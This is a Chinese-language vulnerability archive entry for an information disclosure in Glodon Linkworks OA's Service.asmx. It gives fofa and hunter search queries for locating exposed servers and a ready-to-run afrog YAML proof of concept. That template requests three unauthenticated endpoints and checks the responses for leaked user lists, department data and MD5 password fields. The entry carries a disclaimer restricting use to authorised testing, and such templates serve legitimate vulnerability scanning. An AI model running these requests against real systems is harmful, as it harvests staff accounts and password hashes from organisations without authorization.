---
title: 'glodon-linkworks-Service.asmx-disclosure: 广联达oa Linkworks Service.asmx 敏感信息泄露'
cve: ''
severity: 高危
type: ''
vendor: 广联达
product: glodon-linkworks-Service.asmx
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/glodon-linkworks-Service.asmx-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/NMrc0V8TeUhSdbkxQUeAm181iBCVm__w6-xbaGJgb-oantq9fH1Wzc38IbP1dKz2vLIEsXFeKHWV21YJrpIDLWRNzcFGaxTT3x8qXwWLVn6mUOfoAWQz7DnzWIPFDjkMLfOPcZ5SeMzKnA
references:
- https://cn-sec.com/archives/2041307.html
- https://developer.aliyun.com/article/1333017
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%B9%BF%E8%81%94%E8%BE%BEOA/%E5%B9%BF%E8%81%94%E8%BE%BEOA%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3do.asmx%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/xc_214/article/details/142378215
- https://cn-sec.com/archives/2045784.html
- https://zone.ci/vulns/msec/307889.html
- https://github.com/OracleNep/GlodonScan
- https://cn-sec.com/archives/2522594.html
- https://www.yingjikeji.cn/sys-nd/467.html
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
---

# glodon-linkworks-Service.asmx-disclosure: 广联达oa Linkworks Service.asmx 敏感信息泄露

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NMrc0V8TeUhSdbkxQUeAm181iBCVm__w6-xbaGJgb-oantq9fH1Wzc38IbP1dKz2vLIEsXFeKHWV21YJrpIDLWRNzcFGaxTT3x8qXwWLVn6mUOfoAWQz7DnzWIPFDjkMLfOPcZ5SeMzKnA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：glodon-linkworks-Service.asmx
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

广联达 Linkworks办公OA存在信息泄露，攻击者可通过此漏洞获取网站后台敏感信息。fofa: body="/Services/Identification/"hunter: web.body="/Services/Identification/"

## PoC

```yaml
id: glodon-linkworks-Service.asmx-disclosure

info:
  name: 广联达oa Linkworks Service.asmx 敏感信息泄露
  author: Y3y1ng
  severity: high
  verified: true
  description: |-
    广联达 Linkworks办公OA存在信息泄露，攻击者可通过此漏洞获取网站后台敏感信息。
    fofa: body="/Services/Identification/"
    hunter: web.body="/Services/Identification/"
  reference:
    - https://mp.weixin.qq.com/s/aZCgwwN6aMwfwu4XBKw3vA
  tags: glodon,linkworks,disclosure,oa
  created: 2023/09/18

# Service.asmx泄露地址../Org/service/Service.asmx

rules:
  r0: #验证用户信息泄露
    request:
      method: GET
      path: /Org/service/Service.asmx/GetAllUsersXml
    expression: >
      response.status == 200 &&
      response.headers["content-type"].contains("text/xml") &&
      response.body.bcontains(b"<?xml") &&
      response.body.bcontains(b'UserId=') &&
      response.body.bcontains(b'Code=') &&
      response.body.bcontains(b'SPlantId=') &&
      response.body.bcontains(b'SUserId=')
  r1: #验证公司项目信息泄露
    request:
      method: GET
      path: /Org/service/Service.asmx/GetDeptXml4GEPS
    expression: >
      response.status == 200 &&
      response.headers["content-type"].contains("text/xml") &&
      response.body.bcontains(b"<?xml") &&
      response.body.bcontains(b'ReturnData') &&
      response.body.bcontains(b'NewDataSet') &&
      response.body.bcontains(b'DEP_ID') &&
      response.body.bcontains(b'DEP_PARENT_ID')
  r2: #验证账户密码(MD5)信息泄露
    request:
      method: GET
      path: /Org/service/Service.asmx/GetUserXml4GEPS
    expression: >
      response.status == 200 &&
      response.headers["content-type"].contains("text/xml") &&
      response.body.bcontains(b"<?xml") &&
      response.body.bcontains(b'ReturnData') &&
      response.body.bcontains(b'NewDataSet') &&
      response.body.bcontains(b'USR_ID') &&
      response.body.bcontains(b'USR_CODE')
expression: r0() || r1() || r2()
```

独立文件：[`pocs/2025/2025_glodon-linkworks-service-asmx-disclosure-广联达oa-linkworks-service-asmx-敏感信息泄露.yaml`](../../pocs/2025/2025_glodon-linkworks-service-asmx-disclosure-广联达oa-linkworks-service-asmx-敏感信息泄露.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/glodon-linkworks-Service.asmx-disclosure.yaml
- https://cn-sec.com/archives/2041307.html
- https://developer.aliyun.com/article/1333017
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%B9%BF%E8%81%94%E8%BE%BEOA/%E5%B9%BF%E8%81%94%E8%BE%BEOA%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3do.asmx%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/xc_214/article/details/142378215
- https://cn-sec.com/archives/2045784.html
- https://zone.ci/vulns/msec/307889.html
- https://github.com/OracleNep/GlodonScan
- https://cn-sec.com/archives/2522594.html
- https://www.yingjikeji.cn/sys-nd/467.html
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
